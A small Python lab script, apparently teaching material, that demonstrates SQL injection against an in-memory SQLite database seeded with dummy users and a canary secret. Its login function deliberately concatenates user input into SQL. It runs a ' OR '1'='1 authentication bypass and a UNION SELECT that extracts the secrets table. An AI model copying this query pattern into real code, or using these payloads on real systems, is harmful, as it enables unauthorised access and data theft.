#!/usr/bin/env python3
"""
❌ VULNERABLE SQL auth + lookup — LAB ONLY. Pure Python 3 stdlib (sqlite3), offline, no deps.

SQL INJECTION. The query is built by STRING CONCATENATION of user input, so an attacker can break out
of the string context: authenticate without a password (' OR '1'='1) and pull data from other tables
via UNION. This is a real, runnable demo against an in-memory SQLite DB seeded with a dummy canary.

Backs ../../SQL-Injection.md.  Run:  python3 vulnerable_login.py
"""
import sqlite3


def seed():
    db = sqlite3.connect(":memory:")
    db.executescript("""
        CREATE TABLE users (id INTEGER, username TEXT, password TEXT);
        INSERT INTO users VALUES (1,'alice','s3cr3t-alice'),(2,'admin','s3cr3t-admin');
        CREATE TABLE secrets (name TEXT, value TEXT);
        INSERT INTO secrets VALUES ('api_key','CANARY-7F3A-apikey');
    """)
    return db


def login(db, username, password):
    # BUG: user input concatenated straight into SQL
    q = ("SELECT id, username FROM users "
         f"WHERE username = '{username}' AND password = '{password}'")
    try:
        return q, db.execute(q).fetchall()
    except sqlite3.Error as e:
        return q, f"<sql error: {e}>"


if __name__ == "__main__":
    db = seed()
    print("[1] normal login (alice / wrong):")
    q, r = login(db, "alice", "wrong"); print(f"    rows={r}")

    print("\n[2] auth bypass  (username=alice, password=' OR '1'='1):")
    q, r = login(db, "alice", "' OR '1'='1"); print(f"    query={q}\n    rows={r}")

    print("\n[3] UNION data theft (username pulls secrets table):")
    inj = "x' UNION SELECT name, value FROM secrets-- "
    q, r = login(db, inj, "x"); print(f"    query={q}\n    rows={r}")

    print("\n[=] EVIDENCE: VERIFIED (lab) — auth bypassed without a valid password, and CANARY-7F3A")
    print("    exfiltrated via UNION. String-concatenated SQL = injectable.")
